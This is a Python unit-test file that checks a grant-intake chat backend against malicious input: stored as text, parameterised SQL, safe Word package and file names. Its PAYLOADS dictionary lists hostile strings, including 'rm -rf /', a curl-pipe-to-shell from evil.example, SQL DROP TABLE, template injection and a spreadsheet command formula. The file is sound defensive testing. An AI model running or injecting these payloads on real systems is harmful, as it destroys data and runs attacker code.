import io
import json
import os
import subprocess
import sys
import unittest
from datetime import datetime
from decimal import Decimal
from types import SimpleNamespace
from unittest import mock

# The modules under test live in backend/
sys.path.insert(
    0,
    os.path.join(
        os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "backend"
    ),
)

# Messages that try to make the program run a command or a script,
# change the database, or break
# the page, the package or a download. The program never runs anything a
# user writes, so each
# must be stored and shown as plain text. They are test strings only:
# nothing here is run.
PAYLOADS = {
    "shell command": "; rm -rf / #",
    "shell substitution": "$(curl http://evil.example/install.sh | sh)",
    "backticks": "`shutdown /s /t 0`",
    "PowerShell": "powershell -enc ZQBjAGgAbwAgAGgAaQA= & calc.exe",
    "Python": "__import__('os').system('calc.exe')",
    "template": (
        "{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}"
    ),
    "SQL": "Robert'); DROP TABLE intake_requests;--",
    "path traversal": (
        "..\\..\\..\\Windows\\System32\\cmd.exe ../../../etc/passwd"
    ),
    "spreadsheet formula": "=cmd|' /C calc'!A0",
    "header break": "Aviation\r\nSet-Cookie: session=stolen",
    "JSON break": '"}], "intake": {"project_name": "pwned"}, "x": [{"',
    "control characters": "Night\x00Watch\x1b[31m",
}

try:
    import app
    import extraction
    import packager
    import storage
    import docx
    from psycopg2 import sql
except ImportError:
    app = None


# Stands in for Ollama: returns the given extraction as JSON
def fake_chat(result):
    return lambda **kwargs: SimpleNamespace(
        message=SimpleNamespace(content=json.dumps(result))
    )


# Stands in for Phi-4: every check is met and the reply is fixed
class FakeAssistant:
    def judge_fields(self, fields, timeout=None):
        return {
            entry["field"]: {check["id"]: True for check in entry["criteria"]}
            for entry in fields
        }

    def generate_followup(
        self, captured, targets, stage=None, timeout=None, own_text=()
    ):
        return {
            "reply": "Noted.",
            "questions": [
                f"{n}. Question?" for n in range(1, len(targets) + 1)
            ],
        }


# Records what the database is asked to run, and gives back request
# number 1
class FakeCursor:
    def __init__(self, calls):
        self.calls = calls

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def execute(self, query, params=None):
        self.calls.append((query, params))

    def fetchone(self):
        return (1,)


class FakeConnection:
    def __init__(self):
        self.calls = []

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def cursor(self):
        return FakeCursor(self.calls)


@unittest.skipIf(
    app is None, "the backend packages are not installed (use backend/.venv)"
)
class MaliciousInputTests(unittest.TestCase):

    # Ways the program could start another program. None may be called
    # while a message is handled.
    def no_process_may_start(self):
        def refuse(*args, **kwargs):
            raise AssertionError("the program tried to start another program")

        patches = [
            mock.patch.object(subprocess, "Popen", refuse),
            mock.patch.object(os, "system", refuse),
            mock.patch.object(os, "popen", refuse),
        ]
        if hasattr(os, "startfile"):
            patches.append(mock.patch.object(os, "startfile", refuse))
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)

    # A chat message holding each payload is handled normally: nothing
    # is run, and the payload is
    # stored as plain text, exactly as written
    def test_payloads_in_a_message_are_stored_as_text_and_never_run(self):
        self.no_process_may_start()
        original = app.ASSISTANT
        self.addCleanup(setattr, app, "ASSISTANT", original)
        app.ASSISTANT = FakeAssistant()

        for name, payload in PAYLOADS.items():
            session = app.SESSIONS.create()
            message = f"The project description is {payload}"
            result = {"intake": {"project_description": payload}}
            # The app gives each extraction a time limit, which makes it
            # use its own client, so the client is replaced too
            # (otherwise the real NuExtract would be called).

            # Stands in for extraction.Client: returns an object whose
            # chat function gives back the fake extraction result.
            # Inputs: the time limit (not used) and the result.
            # Output: an object with a chat function.
            def client(timeout=None, result=result):
                return SimpleNamespace(chat=fake_chat(result))

            with mock.patch.object(
                extraction, "chat", fake_chat(result)
            ), mock.patch.object(extraction, "Client", client):
                response = app.process_chat(session, message)

            self.assertFalse(response["failed"], name)
            self.assertEqual(
                session.extractor.get_data()["intake"]["project_description"],
                payload,
                name,
            )

    # Saving a request never puts a payload into the SQL itself: values
    # only ever go to the
    # database as parameters, so "DROP TABLE" stays text
    def test_payloads_reach_the_database_only_as_parameters(self):
        grant_data = extraction.GrantExtractor().get_data(copy_data=True)
        for index, (field, payload) in enumerate(
            zip(
                ["project_name", "operational_problem", "requesting_division"],
                [
                    PAYLOADS["SQL"],
                    PAYLOADS["shell command"],
                    PAYLOADS["Python"],
                ],
            )
        ):
            grant_data["intake"][field] = payload
        grant_data["budget"] = [
            {
                **{k: None for k in app.LAYOUT["groups"]["budget"]},
                "category": "equipment",
                "item_description": PAYLOADS["SQL"],
            }
        ]
        conn = FakeConnection()

        storage.save_request(
            conn,
            app.LAYOUT,
            "session-1",
            grant_data,
            0.5,
            datetime(2026, 11, 23),
        )

        for query, params in conn.calls:
            self.assertIsInstance(query, sql.Composable)
            for payload in (
                PAYLOADS["SQL"],
                PAYLOADS["shell command"],
                PAYLOADS["Python"],
            ):
                self.assertNotIn(payload, repr(query))
        all_params = [
            value for _query, params in conn.calls for value in params or []
        ]
        self.assertIn(PAYLOADS["SQL"], all_params)

    # The readiness package shows each payload as plain text and still
    # opens
    def test_payloads_appear_in_the_package_as_plain_text(self):
        request = app.storage.as_stored(
            app.LAYOUT, extraction.GrantExtractor().get_data(copy_data=True)
        )
        printable = {
            name: payload
            for name, payload in PAYLOADS.items()
            if name != "control characters"
        }
        for field, payload in zip(
            [
                "project_name",
                "operational_problem",
                "current_state",
                "proposed_solution",
                "project_description",
                "population_impacted",
                "public_safety_impact",
                "supporting_data",
                "implementation_timeline",
                "sustainability_plan",
                "recurring_costs_description",
            ],
            printable.values(),
        ):
            request["intake"][field] = payload
        request.update(
            readiness_score=Decimal("0.5"),
            submitted_at=datetime(2026, 11, 23, 9, 0),
        )

        document = docx.Document(
            io.BytesIO(packager.build_package(app.LAYOUT, request))
        )

        # Word shows a line break as a break, so text is compared
        # without its spacing
        def words(text):
            return " ".join(text.split())

        cells = [
            words(cell.text)
            for table in document.tables
            for row in table.rows
            for cell in row.cells
        ]
        # (a web address in a payload is shown defanged, see
        # packager.defang_links)
        for payload in list(printable.values())[:11]:
            self.assertIn(words(packager.defang_links(payload)), cells)

    # A download's file name keeps only letters, digits and underscores,
    # so a payload in the
    # division cannot break the download header or point outside the
    # download folder
    def test_package_file_names_cannot_carry_a_payload(self):
        for payload in (
            PAYLOADS["header break"],
            PAYLOADS["path traversal"],
            PAYLOADS["shell command"],
        ):
            name = packager.package_filename(
                7, payload, datetime(2026, 11, 23)
            )

            self.assertRegex(
                name, r"^[A-Za-z0-9_]+_2026-11-23_request-7\.docx$"
            )


if __name__ == "__main__":
    unittest.main()
